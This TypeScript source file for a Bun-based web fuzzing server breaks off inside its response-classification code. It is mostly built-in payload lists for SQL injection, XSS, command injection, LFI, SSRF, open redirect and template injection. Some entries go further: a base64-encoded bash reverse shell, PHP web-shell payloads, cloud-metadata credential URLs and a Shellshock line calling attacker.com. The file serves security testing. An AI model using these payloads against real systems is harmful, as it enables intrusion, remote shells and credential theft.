/**
 * Fuzzing Engine - Professional Security Testing Tool
 * Similar to WFuzz, FFUF, Burp Intruder
 * 
 * Features:
 * - Multiple payload types (URL, query, POST, header, JSON, form)
 * - Built-in payload sets for common vulnerability testing
 * - Concurrent request handling
 * - Response filtering and analysis
 * - Interesting response auto-detection
 * - Session-based result storage
 * 
 * Port: 3031
 * Runtime: Bun
 */

import { serve } from 'bun';

// ============================================================================
// Types and Interfaces
// ============================================================================

/** Payload types supported by the fuzzer */
export enum FuzzType {
  URL_PATH = 'URL_PATH',
  QUERY_PARAM = 'QUERY_PARAM',
  POST_DATA = 'POST_DATA',
  HEADER = 'HEADER',
  JSON_FIELD = 'JSON_FIELD',
  FORM_FIELD = 'FORM_FIELD'
}

/** Response classification */
export enum ResponseClassification {
  NORMAL = 'NORMAL',
  INTERESTING = 'INTERESTING',
  SUSPICIOUS = 'SUSPICIOUS',
  VULNERABLE = 'VULNERABLE',
  ERROR = 'ERROR'
}

/** Color codes for output (conceptual) */
export enum OutputColor {
  RESET = '\x1b[0m',
  RED = '\x1b[31m',      // Errors, vulnerabilities
  GREEN = '\x1b[32m',    // Success, found items
  YELLOW = '\x1b[33m',   // Warnings, interesting
  BLUE = '\x1b[34m',     // Info
  MAGENTA = '\x1b[35m',  // Highlights
  CYAN = '\x1b[36m',     // Headers
  WHITE = '\x1b[37m'     // Default text
}

/** Fuzzing result for a single payload */
export interface FuzzResult {
  id: string;
  payload: string;
  payloadType: FuzzType;
  url: string;
  method: string;
  statusCode: number;
  statusText: string;
  classification: ResponseClassification;
  contentLength: number;
  words: number;        // Word count in response body
  lines: number;        // Line count in response body
  responseTime: number; // milliseconds
  contentType: string | null;
  headers: Record<string, string>;
  redirectUrl: string | null;
  bodyPreview: string;  // First N chars of response body
  timestamp: Date;
  matchedFilters: string[];
  isInteresting: boolean;
  interestReason?: string;
}

/** Fuzzing session configuration */
export interface FuzzConfig {
  sessionId?: string;
  targetUrl: string;
  method?: 'GET' | 'POST' | 'PUT' | 'PATCH' | 'DELETE' | 'HEAD' | 'OPTIONS';
  fuzzType: FuzzType;
  
  // Payload configuration
  payloads?: string[];
  payloadSet?: PayloadSetName;
  customPayloads?: string[];
  
  // Position configuration (where to inject)
  position?: string;         // Parameter name or header name
  positionIndex?: number;    // For URL path segments
  
  // Request configuration
  headers?: Record<string, string>;
  body?: string | Record<string, unknown>;
  contentType?: string;
  
  // Filtering options
  filterStatusCodes?: number[];
  excludeStatusCodes?: number[];
  filterSize?: { min?: number; max?: number };
  filterWords?: { min?: number; max?: number };
  filterLines?: { min?: number; max?: number };
  filterResponseTime?: { min?: number; max?: number };
  
  // Execution options
  concurrency?: number;
  timeout?: number;
  delay?: number;            // Delay between requests (ms)
  followRedirects?: boolean;
  
  // Output options
  showBodyPreview?: boolean;
  bodyPreviewLength?: number;
  autoClassify?: boolean;
}

/** Available built-in payload sets */
export type PayloadSetName = 
  | 'path_traversal'
  | 'sql_injection'
  | 'xss'
  | 'command_injection'
  | 'common_files'
  | 'numbers'
  | 'characters'
  | 'fuzzdb_paths'
  | 'fuzzdb_params'
  | 'lfi'
  | 'ssrf'
  | 'open_redirect'
  | 'ssti'
  | 'user_agents'
  | 'headers'
  | 'all';

/** Session information */
export interface FuzzSession {
  id: string;
  config: FuzzConfig;
  status: 'created' | 'running' | 'completed' | 'stopped' | 'error';
  startTime: Date;
  endTime?: Date;
  totalPayloads: number;
  completedPayloads: number;
  results: FuzzResult[];
  errors: string[];
  statistics: SessionStatistics;
}

/** Session statistics summary */
export interface SessionStatistics {
  totalRequests: number;
  successfulRequests: number;
  failedRequests: number;
  averageResponseTime: number;
  minResponseTime: number;
  maxResponseTime: number;
  averageContentLength: number;
  byStatusCode: Record<number, number>;
  byClassification: Record<ResponseClassification, number>;
  interestingCount: number;
  suspiciousCount: number;
  vulnerableCount: number;
  duration: number;
  requestsPerSecond: number;
}

/** Dashboard statistics (aggregated) */
export interface DashboardStats {
  activeSessions: number;
  totalSessions: number;
  totalRequests: number;
  totalFindings: number;
  averageRps: number;
  uptime: number;
  recentSessions: SessionSummary[];
}

/** Summary of a session for dashboard */
export interface SessionSummary {
  id: string;
  targetUrl: string;
  fuzzType: FuzzType;
  status: string;
  totalPayloads: number;
  findings: number;
  duration: number;
  createdAt: Date;
}

// ============================================================================
// Built-in Payload Sets
// ============================================================================

/** Path traversal payloads */
const PATH_TRAVERSAL_PAYLOADS = [
  '../',
  '..\\',
  '../..',
  '../../',
  '..../',
  '....//',
  '%2e%2e%2f',
  '%2e%2e/',
  '..%2f',
  '%2e%2e%5c',
  '..%5c',
  '%252e%252e%252f',
  '..%252f',
  '%c0%ae%c0%ae%c0%af',
  '%c0%ae%c0%ae/',
  '..%c0%af',
  // Encoded variations
  '%2e%2e/',
  '.%2e/',
  '%2e./',
  './../',
  '....//',
  '..././',
  '//',
  '....\/',
  // Double encoding
  '%252e%252e%252f',
  '%252e%252e/',
  // UTF-8 encoding
  '%c0%ae%c0%ae%c0%af',
  '%c0%ae%c0%ae/',
  // With null bytes
  '../%00/',
  '..%00/',
  '%00/../',
  // Common targets
  '../etc/passwd',
  '../etc/shadow',
  '../etc/hosts',
  '../proc/self/environ',
  '../var/log/apache2/error.log',
  '../windows/system32/drivers/etc/hosts',
  // Windows specific
  '..\\..\\..\\windows\\system32\\config\\sam',
  '..\\..\\windows\\win.ini',
  '..\\..\\boot.ini',
  // PHP wrappers
  'php://filter/read=convert.base64-encode/resource=index.php',
  'php://input',
  'data://text/plain;base64,SGVsbG8=',
  'expect://id',
  // Java specific
  'WEB-INF/web.xml',
  'META-INF/MANIFEST.MF',
  // Common files
  '../../../etc/passwd%00',
  '../../../etc/passwd%00.jpg',
  '../../../../../../etc/passwd',
  '../../../../../../etc/shadow',
  '....//....//....//etc/passwd',
  '....//....//....//etc/shadow'
];

/** SQL injection basic payloads */
const SQL_INJECTION_PAYLOADS = [
  "'",
  "''",
  '"',
  '""',
  "' OR '1'='1",
  "' OR '1'='1' --",
  "' OR '1'='1' /*",
  "' OR 1=1 --",
  "' OR 1=1#",
  "admin'--",
  "admin' #",
  "' UNION SELECT NULL--",
  "' UNION SELECT NULL,NULL--",
  "' UNION SELECT NULL,NULL,NULL--",
  "1' ORDER BY 1--",
  "1' ORDER BY 2--",
  "1' ORDER BY 3--",
  "1' ORDER BY 10--",
  "' AND 1=1--",
  "' AND 1=2--",
  "' AND '1'='1",
  "' AND '1'='2",
  "'; DROP TABLE users; --",
  "'; INSERT INTO users VALUES('hacked','hacked'); --",
  "1 AND EXTRACTVALUE(1,CONCAT(0x7e,(SELECT VERSION())))",
  "1 AND UPDATEXML(1,CONCAT(0x7e,(SELECT VERSION())),1)",
  "1; WAITFOR DELAY '0:0:5'--",
  "'; SLEEP(5)--",
  "BENCHMARK(10000000,SHA1('test'))",
  "' AND SLEEP(5)--",
  "1' AND IF(1=1,SLEEP(5),0)--",
  // Error based
  "' AND extractvalue(1,concat(0x7e,(SELECT database())))--",
  "' AND updatexml(1,concat(0x7e,(SELECT user())),1)--",
  // Boolean based
  "' AND 1=1 LIMIT 1--",
  "' AND 1=2 LIMIT 1--",
  // Time based
  "'; SELECT SLEEP(5);--",
  // Stacked queries
  "'; SELECT * FROM information_schema.tables;--",
  // Comment variations
  "-- -",
  "#",
  "/*",
  "/**/",
  "!--",
  // Hex encoded
  "0x27",
  // Numeric bypasses
  "1 OR 1=1",
  "1 AND 1=1",
  // Parentheses
  "') OR ('1'='1",
  "')) OR (('1'='1"
];

/** XSS basic payloads */
const XSS_PAYLOADS = [
  '<script>alert(1)</script>',
  '<script>alert(document.cookie)</script>',
  '<img src=x onerror=alert(1)>',
  '<svg onload=alert(1)>',
  '<body onload=alert(1)>',
  '<iframe src="javascript:alert(1)">',
  '<input onfocus=alert(1) autofocus>',
  '<marquee onstart=alert(1)>',
  '<details open ontoggle=alert(1)>',
  '<video><source onerror=alert(1)>',
  '<audio src=x onerror=alert(1)>',
  // Event handlers
  '"><img src=x onerror=alert(1)>',
  "'-alert(1)-'",
  '`-alert(1)-`',
  // Bypass attempts
  '<ScRiPt>alert(1)</ScRiPt>',
  '<IMG SRC=x ONERROR=alert(1)>',
  '<img src=x oNeRrOr=alert(1)>',
  '<svg/onload=alert(1)>',
  '<svg\tonload=alert(1)>',
  '<svg\nonload=alert(1)>',
  '<svg\ronload=alert(1)>',
  // Encoding bypasses
  '&#60;script&#62;alert(1)&#60;/script&#62;',
  '&#x3C;script&#x3E;alert(1)&#x3C;/script&#x3E;',
  // JavaScript URIs
  'javascript:alert(1)',
  'data:text/html,<script>alert(1)</script>',
  // DOM XSS
  '#<script>alert(1)</script>',
  // Template literals
  `${alert(1)}`,
  // Expression based
  '{{constructor.constructor("return this")()}}',
  "#{constructor.constructor('return this')()}",
  // Mutation XSS
  '<noscript><p title="</noscript><img src=x onerror=alert(1)>">',
  // Polyglot
  'jaVasCript:/*-/*`/*\\`/*\'/*"/**/(/* */oNcLiCk=alert() )//%0D%0A%0d%0a//</stYle/</titLe/</teXtarEa/</scRipt/--!>\\x3csVg/<sVg/oNloAd=alert()//>\\x3e',
  // Without parentheses
  '<img src=x onerror=window[`aler`+`t`](1)>',
  '<img src=x onerror=top[`al`+`ert`](1)>',
  '<svg onload=window[`aler`+`t`](document.domain)>',
  // HTML entities
  '&lt;script&gt;alert(1)&lt;/script&gt;'
];

/** Command injection payloads */
const COMMAND_INJECTION_PAYLOADS = [
  '; ls',
  '| ls',
  '$(ls)',
  '`ls`',
  '&& ls',
  '|| ls',
  '; cat /etc/passwd',
  '| cat /etc/passwd',
  '$(cat /etc/passwd)',
  '`cat /etc/passwd`',
  '; whoami',
  '| whoami',
  '$(whoami)',
  '`whoami`',
  '; id',
  '| id',
  '$(id)',
  '`id`',
  '; pwd',
  '| pwd',
  '; uname -a',
  '| uname -a',
  // Windows commands
  '& dir',
  '| dir',
  '& type C:\\Windows\\win.ini',
  '| type C:\\Windows\\win.ini',
  '& whoami',
  '& systeminfo',
  '& net user',
  '& ipconfig /all',
  // Blind command injection
  '; sleep 5',
  '| sleep 5',
  '& ping -c 10 127.0.0.1 &',
  // Newline injection
  '%0als',
  '%0acat /etc/passwd',
  '%0aid',
  // Backtick injection
  '`sleep 10`',
  // Time-based blind
  '; sleep ${RANDOM}',
  '| timeout 5',
  // Chained commands
  '|| true',
  '&& true',
  '; true',
  // IFS manipulation
  '${IFS}ls',
  '{ls,}',
  // Environment variable
  '$PATH',
  '$HOME',
  // Base64 encoded
  'echo YmFzaCAtaSA+JiAvZGV2L3RjcC8xMC4wLjIuMS80NDQ0IDA+Jg==|base64 -d|bash',
  // PHP specific
  '; system("id");',
  '; exec("id");',
  '; shell_exec("id");',
  '; passthru("id");',
  '; popen("id","r");',
  '; proc_open("id",...);',
  // Python specific
  '__import__("os").system("id")',
  'subprocess.check_output("id",shell=True)'
].filter(p => typeof p === 'string');

/** Common filenames */
const COMMON_FILENAMES = [
  'index', 'home', 'main', 'default', 'login', 'logout', 'auth',
  'admin', 'dashboard', 'panel', 'manage', 'control', 'settings',
  'config', 'configuration', 'setup', 'install', 'init', 'start',
  'api', 'v1', 'v2', 'rest', 'graphql', 'graphiql', 'swagger',
  'docs', 'doc', 'help', 'support', 'faq', 'about', 'contact',
  'search', 'find', 'query', 'list', 'view', 'show', 'detail',
  'create', 'edit', 'update', 'delete', 'remove', 'add', 'new',
  'upload', 'download', 'file', 'image', 'photo', 'video', 'audio',
  'user', 'users', 'profile', 'account', 'member', 'guest',
  'product', 'products', 'item', 'items', 'cart', 'order', 'orders',
  'blog', 'post', 'posts', 'article', 'articles', 'news', 'feed',
  'category', 'categories', 'tag', 'tags', 'archive', 'archives',
  'page', 'pages', 'sitemap', 'robots', 'manifest', 'favicon',
  'status', 'health', 'ping', 'metrics', 'stats', 'monitor',
  'debug', 'test', 'demo', 'sample', 'example', 'preview',
  'backup', 'export', 'import', 'report', 'log', 'logs',
  'css', 'js', 'assets', 'static', 'media', 'lib', 'vendor',
  'tmp', 'temp', 'cache', 'session', 'cookie', 'token',
  'webhook', 'callback', 'notify', 'event', 'events',
  'ws', 'socket', 'realtime', 'stream', 'push', 'pull'
];

/** Number sequences */
const NUMBER_PAYLOADS = Array.from({ length: 1000 }, (_, i) => String(i + 1));

/** Special characters */
const CHARACTER_PAYLOADS = [
  // Null byte
  '%00', '\x00',
  // Quotes
  "'", '"', '`',
  // Brackets
  '(', ')', '[', ']', '{', '}',
  // Operators
  '+', '-', '*', '/', '=', '%', '^', '~',
  // Comparison
  '<', '>', '!', '?', ':', ';', ',', '.', '@',
  // Whitespace
  ' ', '\t', '\n', '\r', '\f', '\v',
  // URL encoded
  '%20', '%09', '%0a', '%0d',
  // HTML special
  '&lt;', '&gt;', '&amp;', '&quot;', '&#39;',
  // Unicode
  '%uffff', '%ufffd', '%u0000',
  // SQL wildcards
  '_', '%',
  // Regex special
  '.', '*', '+', '?', '^', '$', '|', '\\',
  // Path separators
  '/', '\\', '//', '\\\\',
  // Double characters
  "''", '""', '()', '{}', '[]', '--', '++', '**',
  // Comments
  '/*', '*/', '#', '--', ';--',
  // Format strings
  '%s', '%n', '%x', '%d', '%p', '%08x',
  // Template injection
  '${}', '#{', '{{', '}}', '{%', '%}'
];

/** FuzzDB-inspired path payloads */
const FUZZDB_PATHS = [
  // Admin paths
  'admin', 'administrator', 'admin/login', 'admin/home', 'admin/index',
  'admin/config', 'admin/users', 'admin/settings', 'admin/dashboard',
  'backend', 'cp', 'cpanel', 'panel', 'controlpanel',
  // API paths
  'api', 'api/v1', 'api/v2', 'api/v1.0', 'api/v2.0',
  'apis', 'rest', 'graphql', 'graphiql', 'playground',
  'service', 'services', 'endpoint', 'endpoints',
  // Auth paths
  'auth', 'authenticate', 'login', 'logout', 'signin', 'signout',
  'signup', 'register', 'forgot', 'reset', 'password',
  'session', 'sessions', 'oauth', 'sso', 'token', 'tokens',
  // User paths
  'user', 'users', 'account', 'accounts', 'profile', 'profiles',
  'member', 'members', 'me', 'my', 'self',
  // Data paths
  'data', 'database', 'db', 'sql', 'query', 'queries',
  'export', 'import', 'dump', 'backup', 'archive',
  // Config paths
  'config', 'conf', 'configuration', 'settings', 'options',
  'env', 'environment', 'properties', 'ini', 'yaml', 'yml',
  // Debug paths
  'debug', 'debugger', 'trace', 'console', 'terminal',
  'test', 'testing', 'dev', 'development', 'staging',
  'phpinfo', 'info', 'server-info', 'server-status',
  // File paths
  'files', 'file', 'upload', 'uploads', 'download', 'downloads',
  'images', 'img', 'photos', 'media', 'assets', 'static',
  'templates', 'views', 'partials', 'components',
  // Log paths
  'log', 'logs', 'logging', 'logger', 'audit',
  'error', 'errors', 'exception', 'exceptions',
  // Misc paths
  'search', 'find', 'lookup', 'browse', 'explore',
  'rss', 'feed', 'atom', 'sitemap', 'robots',
  'status', 'health', 'ping', 'heartbeat', 'monitor',
  'metrics', 'stats', 'statistics', 'analytics', 'reporting',
  'cron', 'job', 'jobs', 'task', 'tasks', 'queue', 'worker',
  'cache', 'redis', 'memcached', 'session', 'cookie',
  'mail', 'email', 'message', 'messages', 'notification',
  'help', 'support', 'faq', 'docs', 'documentation', 'wiki',
  'shop', 'store', 'cart', 'checkout', 'payment', 'billing',
  'blog', 'news', 'post', 'article', 'page', 'content'
];

/** FuzzDB-inspired parameter names */
const FUZZDB_PARAMS = [
  // Common params
  'id', 'Id', 'ID', 'user_id', 'userId', 'userid',
  'name', 'Name', 'username', 'user_name', 'uname',
  'email', 'Email', 'mail', 'email_address',
  'pass', 'password', 'passwd', 'pwd', 'pw',
  'token', 'csrf_token', 'auth_token', 'access_token',
  'key', 'api_key', 'apikey', 'secret', 'secret_key',
  // Action params
  'action', 'act', 'do', 'cmd', 'command', 'exec', 'execute',
  'method', 'type', 'mode', 'format', 'output', 'callback',
  // Search/filter params
  'q', 'query', 'search', 'keyword', 'term', 'filter',
  'sort', 'order', 'by', 'dir', 'direction', 'asc', 'desc',
  'page', 'pagenum', 'pagesize', 'limit', 'offset', 'start', 'count',
  // Object params
  'file', 'filename', 'path', 'dir', 'directory', 'folder',
  'url', 'uri', 'link', 'href', 'ref', 'redirect', 'next', 'return',
  'src', 'source', 'dest', 'destination', 'target',
  // Data params
  'data', 'value', 'val', 'values', 'content', 'body', 'text',
  'json', 'xml', 'html', 'raw', 'input',
  // State params
  'state', 'status', 'code', 'msg', 'message', 'error',
  'success', 'result', 'response', 'return',
  // Config params
  'lang', 'language', 'locale', 'country', 'region',
  'theme', 'style', 'skin', 'layout', 'template', 'view',
  'debug', 'verbose', 'log', 'level',
  // Technical params
  'callback', 'jsonp', 'cb', '_callback', 'jsonpCallback',
  'utf8', 'charset', 'encoding', 'compress', 'gzip',
  'version', 'ver', 'v', 'build', 'revision',
  // Security params
  'role', 'roles', 'perm', 'permission', 'permissions',
  'group', 'groups', 'team', 'org', 'organization',
  'client_id', 'client_secret', 'grant_type', 'scope',
  // Timestamp params
  'date', 'time', 'timestamp', 'ts', 'from', 'to',
  'created', 'updated', 'modified', 'expires', 'ttl',
  // Boolean params
  'enabled', 'disabled', 'active', 'inactive', 'hidden',
  'public', 'private', 'secure', 'ssl', 'https',
  'ajax', 'xhr', 'fetch', 'async', 'cached'
];

/** LFI (Local File Inclusion) payloads */
const LFI_PAYLOADS = [
  '/etc/passwd',
  '/etc/shadow',
  '/etc/hosts',
  '/etc/issue',
  '/etc/motd',
  '/etc/group',
  '/etc/resolv.conf',
  '/etc/hostname',
  '/proc/self/environ',
  '/proc/self/cmdline',
  '/proc/self/fd/0',
  '/proc/self/cgroup',
  '/proc/version',
  '/proc/cpuinfo',
  '/var/log/auth.log',
  '/var/log/syslog',
  '/var/log/apache2/access.log',
  '/var/log/apache2/error.log',
  '/var/log/nginx/access.log',
  '/var/log/nginx/error.log',
  '/apache/logs/error.log',
  '/logs/error.log',
  '../httpd.conf',
  '../nginx.conf',
  '/Windows/System32/drivers/etc/hosts',
  '/Windows/System32/inetsrv/MetaBase.xml',
  '/Windows/win.ini',
  '/Windows/Panther/unattend.xml',
  '/Windows/repair/SAM',
  'php://filter/read=convert.base64-encode/resource=index.php',
  'php://filter/convert.base64-encode/resource=index.php',
  'php://input',
  'data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjbWQnXSk7ID8+',
  'expect://id',
  'zip:///shell.zip%23shell.php',
  'phar://shell.phar',
  '/dev/null',
  '/dev/random',
  '/dev/urandom',
  'NULL',
  'null',
  '....//....//....//etc/passwd',
  '..../..../..../etc/passwd',
  '%2e%2e%2f%2e%2e%2f%2e%2e%2fetc%2fpasswd',
  '..%252f..%252f..%252fetc%252fpasswd',
  '..%c0%af..%c0%af..%c0%afetc%c0%afpasswd',
  '/etc/passwd%00',
  '/etc/passwd%00.jpg',
  '/etc/passwd%00.png',
  '/etc/passwd%00.html'
];

/** SSRF (Server-Side Request Forgery) payloads */
const SSRF_PAYLOADS = [
  // Internal services
  'http://localhost',
  'http://localhost:80',
  'http://localhost:443',
  'http://localhost:8080',
  'http://localhost:3000',
  'http://localhost:3306',
  'http://localhost:6379',
  'http://127.0.0.1',
  'http://127.0.0.1:80',
  'http://127.0.0.1:22',
  'http://127.0.0.1:3306',
  'http://127.0.0.1:6379',
  'http://0.0.0.0',
  'http://0177.0.0.1',
  'http://2130706433',       // 127.0.0.1 decimal
  'http://0x7f000001',       // 127.0.0.1 hex
  'http://0x7f.0.0.1',       // Mixed notation
  'http://0',                // In some contexts resolves to localhost
  'http://127.1',
  'http://127.0.1',
  'http://[::1]',
  'http://[::]:80',
  'http://[0:0:0:0:0:0:0:1]',
  // DNS rebinding variants
  'http://localtest.me',
  'http://local.host',
  'http://local',
  'http://internal',
  'http://intranet',
  'http://private',
  'http://localhost.xip.io',
  'http://127.0.0.1.xip.io',
  // Cloud metadata
  'http://169.254.169.254/latest/meta-data/',
  'http://169.254.169.254/latest/user-data/',
  'http://169.254.169.254/latest/meta-data/iam/security-credentials/',
  'http://metadata.google.internal/computeMetadata/v1/',
  'http://metadata.google.internal/computeMetadata/v1/project/attributes/',
  'http://100.100.100.200/latest/meta-data/',   // Alibaba Cloud
  'http://169.254.170.2/',                      // Oracle Cloud
  // Protocol smuggling
  'file:///etc/passwd',
  'file://localhost/etc/passwd',
  'dict://127.0.0.1:6379/INFO',
  'gopher://127.0.0.1:6379/_INFO',
  'ftp://127.0.0.1:21',
  'tftp://127.0.0.1:69',
  'ldap://127.0.0.1:389',
  'smtp://127.0.0.1:25',
  // Bypass techniques
  'http://localhost%23@evil.com',
  'http://evil.com@localhost',
  'http://localhost.evil.com',
  'http://localhost#.evil.com',
  'http://evil.com%00@localhost',
  'http://localhost:.80',
  'http://localhost:/',
  'http:\\\\localhost\\',
  'http://locall\\host',
  'http://locahost',
  'http://localho st',
  'http://local host',
  // IPv6 mapped
  'http://[::ffff:127.0.0.1]',
  'http://[0000:0000:0000:0000:0000:ffff:7f00:0001]'
];

/** Open Redirect payloads */
const OPEN_REDIRECT_PAYLOADS = [
  '//evil.com',
  '///evil.com',
  '////evil.com',
  '/\\/evil.com',
  '/\\evil.com',
  'https://evil.com',
  'http://evil.com',
  '//evil.com/',
  '///evil.com/',
  'https:evil.com',
  'http:evil.com',
  'https:/evil.com',
  'http:/evil.com',
  'https://evil.com@legit.com',
  'http://evil.com@legit.com',
  '//evil.com@legit.com',
  '/\evil.com',
  '/\evil.com/',
  '\/\/evil.com/',
  '/\/evil.com/',
  'https://legit.com.evil.com',
  'https://legit.com/evil.com',
  'https://legit.com#evil.com',
  'https://legit.com/.evil.com',
  'https://legit.com?evil.com',
  'https://legit.com\@evil.com',
  'https://legit.com\/@evil.com',
  'https://legit.com/@evil.com',
  'https://legit.com@//evil.com',
  'https://legit.com\\@evil.com',
  'javascript:window.location.href="https://evil.com"',
  'data:text/html,<script>window.location.href="https://evil.com"</script>',
  '%0d%0aLocation:%20https://evil.com',
  '%0d%0alocation:%20https://evil.com',
  '%0d%0a%0d%0a<SCRIPT>alert(document.location="https://evil.com")</SCRIPT>',
  'https://evil.com%2f%2e%2e',
  'https://evil.com/%2f..',
  '/redirect?url=https://evil.com',
  '/redirect?url=//evil.com',
  '/redirect?url=/\\evil.com',
  '/out?to=//evil.com',
  '/out?to=\\/evil.com',
  '/next=https://evil.com',
  '/url=//evil.com',
  '/target=//evil.com',
  '/rurl=//evil.com',
  '/dest=//evil.com',
  '/redir=//evil.com',
  '/return_to=//evil.com',
  '/return_url=//evil.com',
  '/goto=//evil.com',
  '/link=//evil.com',
  '/continue=//evil.com',
  '/domain=//evil.com',
  '/callback_url=//evil.com'
];

/** SSTI (Server-Side Template Injection) payloads */
const SSTI_PAYLOADS = [
  // Jinja2
  '{{7*7}}',
  '{{config}}',
  '{{self.__init__.__globals__}}',
  "{{''.__class__.__mro__[1].__subclasses__()}}",
  "{{''.__class__.__mro__[2].__subclasses__()[40]('/etc/passwd').read()}}",
  "{% for c in [].__class__.__base__.__subclasses__() %}{% if c.__name__=='catch_warnings' %}{{ c.__init__.__globals__['__builtins__'].eval(\"__import__('os').popen('id').read()\") }}{% endif %}{% endfor %}",
  // Twig
  '{{_self.env.display("id")}}',
  '{{_self.env.registerUndefinedFilterCallback("exec")}}{{_self.env.getFilter("id")}}',
  // FreeMarker
  '${"freemarker.template.utility.Execute"?new()("id")}',
  // Velocity
  '#set($x=\'\')##$x.class.forName("java.lang.Runtime").getRuntime().exec("id")',
  // Mako
  '${__import__("os").popen("id").read()}',
  // Smarty
  '{php}echo system(\'id\');{/php}',
  '{Smarty_Internal_Write_File::writeFile($SCRIPT_NAME,"<?php passthru($_GET[\'cmd\']); ?>",self::clearConfig())}',
  // ERB (Ruby)
  '<%= system("id") %>',
  // Tornado
  '{% module M %} {% end %}',
  // Django
  '{% debug %}',
  // General template markers
  '${7*7}',
  '#{7*7}',
  '<%= 7*7 %}',
  '${{7*7}}',
  'a{{7*7}}b',
  '${"aaaa".toUpperCase()}',
  '#{"aaaa".toUpperCase()}',
  '<%= "aaaa".toUpperCase() %>'
].map(p => String(p));

/** User-Agent payloads */
const USER_AGENT_PAYLOADS = [
  // Standard browsers
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
  'Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36',
  'Mozilla/5.0 (Windows NT 10.0; Win64; x64; rv:121.0) Gecko/20100101 Firefox/121.0',
  'Mozilla/5.0 (Macintosh; Intel Mac OS X 14.2; rv:121.0) Gecko/20100101 Firefox/121.0',
  // Mobile
  'Mozilla/5.0 (iPhone; CPU iPhone OS 17_2 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/17.2 Mobile/15E148 Safari/604.1',
  'Mozilla/5.0 (Linux; Android 14; Pixel 8 Pro) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36',
  // Bots/Crawlers
  'Googlebot/2.1 (+http://www.google.com/bot.html)',
  'Mozilla/5.0 (compatible; bingbot/2.0; +http://www.bing.com/bingbot.htm)',
  'Mozilla/5.0 (compatible; AhrefsBot/7.0; +http://www.ahrefs.com/robot/)',
  'facebookexternalhit/1.1 (+http://www.facebook.com/externalhit_uatext.php)',
  // Security tools
  'Mozilla/5.0 (compatible; Nikto/2.1.6)',
  'Mozilla/5.0 (compatible; Nmap Scripting Engine; https://nmap.org/book/nse.html)',
  'Mozilla/5.0 (compatible; w3af/2.0.0)',
  'SQLMap/1.7.2#stable (http://sqlmap.org)',
  // Empty/missing
  '',
  ' ',
  // Malformed
  '() { :; }; /bin/ping -c 1 attacker.com',  // Shellshock test
  '<?php phpinfo(); ?>',
  '<script>alert(1)</script>',
  '../../etc/passwd',
  // Custom
  'SecurityAuditTool/1.0',
  'PenetrationTest/1.0',
  'VulnerabilityScanner/1.0'
];

/** Header-related payloads */
const HEADER_PAYLOADS = [
  'X-Forwarded-For: 127.0.0.1',
  'X-Forwarded-For: ::1',
  'X-Forwarded-For: 169.254.169.254',
  'X-Forwarded-Host: evil.com',
  'X-Forwarded-Server: evil.com',
  'X-Forwarded-Scheme: https',
  'X-Forwarded-Proto: https',
  'X-Forwarded-SSL: on',
  'X-Original-URL: /admin',
  'X-Rewrite-URL: /admin',
  'X-Original-Host: admin',
  'X-Host: admin',
  'X-Forwarded-Prefix: /admin',
  'Accept-Encoding: gzip, deflate, br',
  'Accept-Language: en-US,en;q=0.9',
  'Connection: keep-alive',
  'Cache-Control: no-cache',
  'Pragma: no-cache',
  'Origin: https://evil.com',
  'Referer: https://evil.com',
  'Cookie: session=test; admin=true',
  'Authorization: Basic YWRtaW46cGFzc3dvcmQ=',
  'Authorization: Bearer eyJhbGciOiJIUzI1NiIsInR5cCI6IkpXVCJ9.test',
  'Content-Type: application/x-www-form-urlencoded',
  'Content-Type: multipart/form-data',
  'Content-Type: application/json',
  'X-Requested-With: XMLHttpRequest',
  'X-HTTP-Method-OVERRIDE: PUT',
  'X-HTTP-Method: DELETE',
  'X-Method-Override: PUT',
  'If-None-Match: "*',
  'If-Match: "*',
  'Range: bytes=0-*,,-1',
  'Expect: 100-continue',
  'TE: deflate',
  'Upgrade-Insecure-Requests: 1',
  'Sec-Fetch-Dest: document',
  'Sec-Fetch-Mode: navigate',
  'Sec-Fetch-Site: none',
  'Sec-Fetch-User: ?1',
  'Save-Data: on',
  'DNT: 1',
  'Insomnia/2023.5.128'
];

// ============================================================================
// Payload Set Registry
// ============================================================================

/** All available payload sets indexed by name */
const PAYLOAD_SETS: Record<PayloadSetName, string[]> = {
  path_traversal: PATH_TRAVERSAL_PAYLOADS,
  sql_injection: SQL_INJECTION_PAYLOADS,
  xss: XSS_PAYLOADS,
  command_injection: COMMAND_INJECTION_PAYLOADS,
  common_files: COMMON_FILENAMES,
  numbers: NUMBER_PAYLOADS,
  characters: CHARACTER_PAYLOADS,
  fuzzdb_paths: FUZZDB_PATHS,
  fuzzdb_params: FUZZDB_PARAMS,
  lfi: LFI_PAYLOADS,
  ssrf: SSRF_PAYLOADS,
  open_redirect: OPEN_REDIRECT_PAYLOADS,
  ssti: SSTI_PAYLOADS,
  user_agents: USER_AGENT_PAYLOADS,
  headers: HEADER_PAYLOADS,
  all: [
    ...PATH_TRAVERSAL_PAYLOADS.slice(0, 50),
    ...SQL_INJECTION_PAYLOADS.slice(0, 30),
    ...XSS_PAYLOADS.slice(0, 30),
    ...COMMAND_INJECTION_PAYLOADS.slice(0, 20),
    ...COMMON_FILENAMES,
    ...FUZZDB_PATHS,
    ...FUZZDB_PARAMS,
    ...LFI_PAYLOADS.slice(0, 30),
    ...SSRF_PAYLOADS.slice(0, 30),
    ...OPEN_REDIRECT_PAYLOADS.slice(0, 20)
  ]
};

// ============================================================================
// Response Classification Logic
// ============================================================================

/**
 * Classify a response as potentially interesting/suspicious
 * @param result - The fuzz result to classify
 * @returns Classification with optional reason
 */
function classifyResponse(result: FuzzResult): { classification: ResponseClassification; reason?: string } {
  const reasons: string[] = [];
  
  // Check for error messages indicating potential vulnerability
  const sqlErrorPatterns = [
    /sql syntax/i, /mysql/i, /sqlite/i, /postgresql/i, /oracle/i,
    /unclosed quotation mark/i, /quoted string not properly terminated/i,
    /mysql_fetch_array/i, /mysql_num_rows/i, /mysql_result/i,
    /ORA-\d+/i, /PLS-/i, /Microsoft OLE DB Provider for ODBC Drivers/i,
